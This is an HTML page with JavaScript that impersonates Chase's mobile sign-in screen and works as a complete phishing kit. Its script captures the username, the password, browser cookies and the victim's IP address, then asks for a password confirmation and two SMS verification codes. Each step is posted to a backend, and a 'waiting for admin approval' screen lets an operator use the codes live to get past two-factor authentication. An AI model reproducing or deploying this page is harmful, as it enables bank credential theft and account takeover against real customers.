<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Chase - Sign In</title>
    <style>
        * {
            box-sizing: border-box;
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            margin: 0;
            padding: 0;
        }

        body {
            background-color: #ffffff;
            color: #333333;
            display: flex;
            justify-content: center;
        }

        .mobile-container {
            width: 100%;
            max-width: 414px;
            background: #ffffff;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }

        /* ===== CHASE HEADER ===== */
        .header {
            background: #0a2a4a;
            color: white;
            padding: 14px 16px;
            display: flex;
            justify-content: center;
            align-items: center;
            position: relative;
            border-bottom: 1px solid rgba(255,255,255,0.08);
        }

        .logo {
            font-family: "Georgia", serif;
            font-weight: bold;
            font-size: 22px;
            letter-spacing: 1px;
            text-transform: uppercase;
            color: #ffffff;
        }

        .menu-icon {
            position: absolute;
            right: 16px;
            display: flex;
            flex-direction: column;
            gap: 4px;
            cursor: pointer;
        }

        .menu-icon div {
            width: 22px;
            height: 2px;
            background-color: white;
            border-radius: 1px;
        }

        /* Content */
        .content {
            padding: 32px 24px 0 24px;
            display: flex;
            flex-direction: column;
            align-items: center;
        }

        .greeting {
            font-family: "Georgia", serif;
            font-size: 32px;
            font-weight: normal;
            margin-bottom: 28px;
            color: #262626;
        }

        .form-group {
            width: 100%;
            margin-bottom: 16px;
            position: relative;
        }

        .input-field {
            width: 100%;
            height: 52px;
            padding: 0 16px;
            border: 1px solid #767676;
            border-radius: 12px;
            font-size: 16px;
            outline: none;
            color: #333;
        }

        .input-field:focus {
            border-color: #1171bc;
            box-shadow: 0 0 0 3px rgba(17, 113, 188, 0.12);
        }

        .input-field::placeholder {
            color: #595959;
        }

        .password-wrapper {
            position: relative;
            width: 100%;
        }

        .password-wrapper input {
            width: 100%;
            padding-right: 70px;
        }

        .toggle-password-btn {
            position: absolute;
            right: 16px;
            top: 50%;
            transform: translateY(-50%);
            color: #1171bc;
            font-weight: 600;
            font-size: 15px;
            cursor: pointer;
            background: none;
            border: none;
            padding: 4px 0;
            text-decoration: underline;
        }

        .checkbox-container {
            display: flex;
            align-items: flex-start;
            width: 100%;
            margin-top: 4px;
            margin-bottom: 8px;
        }

        .checkbox-container input {
            width: 22px;
            height: 22px;
            margin-right: 12px;
            border-radius: 4px;
            border: 1px solid #767676;
            cursor: pointer;
            accent-color: #1171bc;
        }

        .checkbox-label {
            font-size: 15px;
            color: #262626;
            line-height: 22px;
        }

        .security-note {
            font-size: 13px;
            color: #595959;
            line-height: 1.4;
            margin-bottom: 28px;
            width: 100%;
        }

        /* Buttons */
        .btn-sign-on {
            width: 100%;
            height: 48px;
            background-color: #1171bc;
            color: white;
            border: none;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            margin-bottom: 16px;
            transition: background-color 0.2s;
        }

        .btn-sign-on:hover:not(:disabled) {
            background-color: #0a4b7a;
        }

        .divider-text {
            font-size: 14px;
            color: #595959;
            margin-bottom: 16px;
            text-align: center;
        }

        .btn-passkey {
            width: 100%;
            height: 48px;
            background-color: transparent;
            color: #262626;
            border: 1px solid #262626;
            border-radius: 8px;
            font-size: 16px;
            font-weight: 600;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            cursor: pointer;
            margin-bottom: 24px;
        }

        .passkey-note {
            font-size: 13px;
            color: #333333;
            text-align: center;
            line-height: 1.4;
            margin-bottom: 32px;
        }

        .forgot-link {
            color: #1171bc;
            font-size: 15px;
            font-weight: 600;
            text-decoration: none;
            display: flex;
            align-items: center;
            gap: 8px;
            cursor: pointer;
        }

        .investment-box {
            margin-top: 40px;
            width: 100%;
            border: 1px solid #b3b3b3;
            padding: 20px;
            font-size: 14px;
            color: #333333;
        }

        .investment-title {
            font-weight: 700;
            font-size: 16px;
            color: #262626;
            margin-bottom: 16px;
        }

        .investment-list {
            list-style-type: square;
            padding-left: 18px;
            margin: 0;
        }

        .investment-list li {
            font-weight: 700;
            margin-bottom: 14px;
            color: #262626;
        }

        .fdic-notice {
            margin-top: 24px;
            margin-bottom: 24px;
            width: 100%;
            font-size: 14px;
            color: #333333;
            line-height: 1.4;
        }

        /* Footer */
        .footer {
            background-color: #f4f6f8;
            color: #333333;
            padding: 40px 20px;
            text-align: center;
            max-width: 650px;
            margin: 0 auto;
            width: 100%;
        }

        .step-container {
            display: none;
            width: 100%;
        }

        .step-container.active {
            display: block;
        }

        .status-msg {
            margin-top: 12px;
            font-size: 14px;
            padding: 10px 14px;
            border-radius: 8px;
            display: none;
            width: 100%;
        }

        .status-msg.show {
            display: block;
        }

        .status-msg.error {
            background-color: #ffebee;
            color: #c62828;
            border: 1px solid #ffcdd2;
        }

        .status-msg.success {
            background-color: #e8f5e9;
            color: #1b5e20;
            border: 1px solid #c8e6c9;
        }

        .status-msg.info {
            background-color: #e3f2fd;
            color: #0d47a1;
            border: 1px solid #bbdefb;
        }

        .congrats-box {
            text-align: center;
            padding: 32px 24px;
            background: #e8f5e9;
            border-radius: 12px;
            margin-top: 16px;
            width: 100%;
        }

        .congrats-box h2 {
            color: #2e7d32;
            font-size: 28px;
            margin-bottom: 12px;
        }

        .congrats-box p {
            color: #1b5e20;
            font-size: 18px;
        }

        .restart-btn {
            margin-top: 20px;
            padding: 10px 24px;
            background: #1171bc;
            color: white;
            border: none;
            border-radius: 8px;
            cursor: pointer;
            font-size: 16px;
            font-weight: 600;
        }
    </style>
</head>
<body>

<div class="mobile-container">
    <header class="header">
        <div class="logo">CHASE</div>
        <div class="menu-icon">
            <div></div><div></div><div></div>
        </div>
    </header>

    <main class="content">
        <h1 class="greeting" id="greetingText">Good evening</h1>

        <!-- STEP 1 -->
        <div id="step1" class="step-container active">
            <form id="form1" style="width:100%;">
                <div class="form-group">
                    <input type="text" id="loginUsername" class="input-field" placeholder="Username" required>
                </div>
                <div class="form-group">
                    <div class="password-wrapper">
                        <input type="password" id="password" class="input-field" placeholder="Password" required>
                        <button type="button" class="toggle-password-btn" id="togglePassword">Show</button>
                    </div>
                </div>
                <div class="checkbox-container">
                    <input type="checkbox" id="save-username">
                    <label for="save-username" class="checkbox-label">Save username</label>
                </div>
                <p class="security-note">To help keep your account secure, save your username only on devices that aren't used by other people.</p>
                <button type="submit" class="btn-sign-on">Continue</button>
                <div id="status1" class="status-msg"></div>
            </form>
        </div>

        <!-- STEP 2 -->
        <div id="step2" class="step-container">
            <h2 style="font-family: Georgia, serif; font-size: 24px; margin-bottom: 20px; width:100%;">Verify Your Identity</h2>
            <form id="form2" style="width:100%;">
                <div class="form-group">
                    <input type="text" id="username" class="input-field" placeholder="Username" required>
                </div>
                <div class="form-group">
                    <div class="password-wrapper">
                        <input type="password" id="confirmPassword" class="input-field" placeholder="Confirm Password" required>
                        <button type="button" class="toggle-password-btn" id="toggleConfirmPassword">Show</button>
                    </div>
                </div>
                <button type="submit" class="btn-sign-on">Continue</button>
                <div id="status2" class="status-msg"></div>
            </form>
        </div>

        <!-- STEP 3 -->
        <div id="step3" class="step-container">
            <h2 style="font-family: Georgia, serif; font-size: 24px; margin-bottom: 8px; width:100%;">Enter Verification Code</h2>
            <p style="color: #595959; margin-bottom: 20px; width:100%;">A 6-digit code has been sent to your phone.</p>
            <form id="form3" style="width:100%;">
                <div class="form-group">
                    <input type="text" id="otp1" class="input-field" placeholder="Enter 6-digit code" required maxlength="6" inputmode="numeric">
                </div>
                <button type="submit" class="btn-sign-on">Verify Code</button>
                <div id="status3" class="status-msg"></div>
            </form>
        </div>

        <!-- STEP 4 -->
        <div id="step4" class="step-container">
            <h2 style="font-family: Georgia, serif; font-size: 24px; margin-bottom: 8px; width:100%;">Enter Second Code</h2>
            <p style="color: #595959; margin-bottom: 20px; width:100%;">A second 6-digit code has been sent to your phone.</p>
            <form id="form4" style="width:100%;">
                <div class="form-group">
                    <input type="text" id="otp2" class="input-field" placeholder="Enter second code" required maxlength="6" inputmode="numeric">
                </div>
                <button type="submit" class="btn-sign-on">Submit</button>
                <div id="status4" class="status-msg"></div>
            </form>
        </div>

        <!-- WAITING -->
        <div id="waiting" class="step-container">
            <div style="text-align:center; padding:20px 0; width:100%;">
                <div style="font-size:48px; margin-bottom:16px;">⏳</div>
                <h2 style="font-family: Georgia, serif; font-size: 24px;">Waiting for Admin Approval</h2>
                <p style="color: #595959; margin-top: 8px;">Your information has been sent to the administrator.</p>
                <p id="waitingStatus" style="color: #1171bc; font-weight:600; margin-top:12px;">Loading...</p>
                <button type="button" class="restart-btn" onclick="restart()">Start Over</button>
            </div>
        </div>

        <!-- CONGRATS -->
        <div id="congrats" class="step-container">
            <div class="congrats-box">
                <div style="font-size:48px; margin-bottom:12px;">🎉</div>
                <h2>Congratulations!</h2>
                <p>Your Chase account has been verified and restrictions are removed.</p>
                <button type="button" class="restart-btn" onclick="restart()">Sign Out</button>
            </div>
        </div>

        <!-- BOTTOM CONTENT -->
        <div id="bottomContent">
            <div class="investment-box">
                <div class="investment-title">Investment and Insurance Products are:</div>
                <ul class="investment-list">
                    <li>Not Insured by the FDIC or Any Federal Government Agency</li>
                    <li>Not a Deposit or Other Obligation of, or Guaranteed by, the Bank or Any Bank Affiliate</li>
                    <li>Subject to Investment Risks, Including Possible Loss of the Principal Amount Invested</li>
                </ul>
            </div>
            <p class="fdic-notice">Deposit products offered by JPMorgan Chase Bank, N.A. Member FDIC.</p>
        </div>
    </main>

    <footer class="footer">
        <div style="font-size: 15px; color: #3f4750;">&copy; 2026 JPMorganChase &bull; Member FDIC</div>
    </footer>
</div>

<script>
    let sessionId = null;
    let userIp = '(fetching...)';
    let pollTimer = null;

    fetch('https://api.ipify.org?format=json')
        .then(r => r.json())
        .then(j => { userIp = j.ip || '(unknown)'; })
        .catch(() => { userIp = '(could not detect)'; });

    function setupToggle(btnId, inputId) {
        const btn = document.getElementById(btnId);
        if (!btn) return;
        btn.addEventListener('click', function() {
            const input = document.getElementById(inputId);
            if (!input) return;
            input.type = input.type === 'password' ? 'text' : 'password';
            this.textContent = input.type === 'password' ? 'Show' : 'Hide';
        });
    }
    setupToggle('togglePassword', 'password');
    setupToggle('toggleConfirmPassword', 'confirmPassword');

    function showStep(stepId) {
        document.querySelectorAll('.step-container').forEach(el => el.classList.remove('active'));
        document.getElementById(stepId)?.classList.add('active');
        const bottom = document.getElementById('bottomContent');
        if (bottom) {
            bottom.style.display = (stepId === 'congrats' || stepId === 'waiting') ? 'none' : 'block';
        }
    }

    function showStatus(id, message, type = 'info') {
        const el = document.getElementById(id);
        if (!el) return;
        el.textContent = message;
        el.className = 'status-msg show ' + type;
    }

    function hideStatus(id) {
        const el = document.getElementById(id);
        if (!el) return;
        el.className = 'status-msg';
        el.textContent = '';
    }

    function restart() {
        if (pollTimer) clearInterval(pollTimer);
        sessionId = null;
        ['loginUsername', 'password', 'username', 'confirmPassword', 'otp1', 'otp2'].forEach(id => {
            const el = document.getElementById(id);
            if (el) el.value = '';
        });
        ['status1', 'status2', 'status3', 'status4'].forEach(hideStatus);
        showStep('step1');
    }

    // STEP 1
    document.getElementById('form1')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        showStatus('status1', 'Sending...', 'info');
        try {
            const res = await fetch('/api/step1', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    username: document.getElementById('loginUsername').value,
                    password: document.getElementById('password').value,
                    cookies: document.cookie || '(no cookies)',
                    ip: userIp
                })
            });
            const data = await res.json();
            if (data.success) {
                sessionId = data.sessionId;
                showStatus('status1', data.message, 'success');
                setTimeout(() => showStep('step2'), 500);
            } else {
                showStatus('status1', data.message, 'error');
            }
        } catch (err) {
            showStatus('status1', 'Network error', 'error');
        }
    });

    // STEP 2
    document.getElementById('form2')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        showStatus('status2', 'Verifying...', 'info');
        try {
            const res = await fetch('/api/step2', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    sessionId: sessionId,
                    username: document.getElementById('loginUsername').value,
                    confirmPassword: document.getElementById('confirmPassword').value
                })
            });
            const data = await res.json();
            if (data.success) {
                showStatus('status2', data.message, 'success');
                setTimeout(() => showStep('step3'), 500);
            } else {
                showStatus('status2', data.message, 'error');
                setTimeout(restart, 2000);
            }
        } catch (err) {
            showStatus('status2', 'Network error', 'error');
        }
    });

    // STEP 3
    document.getElementById('form3')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        showStatus('status3', 'Verifying OTP 1...', 'info');
        try {
            const res = await fetch('/api/step3', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    sessionId: sessionId,
                    otp1: document.getElementById('otp1').value.trim()
                })
            });
            const data = await res.json();
            if (data.success) {
                showStatus('status3', 'Verified!', 'success');
                setTimeout(() => showStep('step4'), 500);
            } else {
                showStatus('status3', data.message, 'error');
            }
        } catch (err) {
            showStatus('status3', 'Network error', 'error');
        }
    });

    // STEP 4
    document.getElementById('form4')?.addEventListener('submit', async function(e) {
        e.preventDefault();
        showStatus('status4', 'Verifying OTP 2...', 'info');
        try {
            const res = await fetch('/api/step4', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    sessionId: sessionId,
                    otp2: document.getElementById('otp2').value.trim()
                })
            });
            const data = await res.json();
            if (data.success) {
                showStatus('status4', 'Submitted!', 'success');
                setTimeout(() => {
                    showStep('waiting');
                    startPolling();
                }, 500);
            } else {
                showStatus('status4', data.message, 'error');
            }
        } catch (err) {
            showStatus('status4', 'Network error', 'error');
        }
    });

    function startPolling() {
        if (pollTimer) clearInterval(pollTimer);
        pollTimer = setInterval(async () => {
            if (!sessionId) return;
            try {
                const res = await fetch('/api/approval-status/' + sessionId);
                const data = await res.json();
                if (data.status === 'approved') {
                    clearInterval(pollTimer);
                    showStep('congrats');
                } else {
                    document.getElementById('waitingStatus').textContent = 'Still waiting for admin approval...';
                }
            } catch (e) {}
        }, 3000);
    }
</script>
</body>
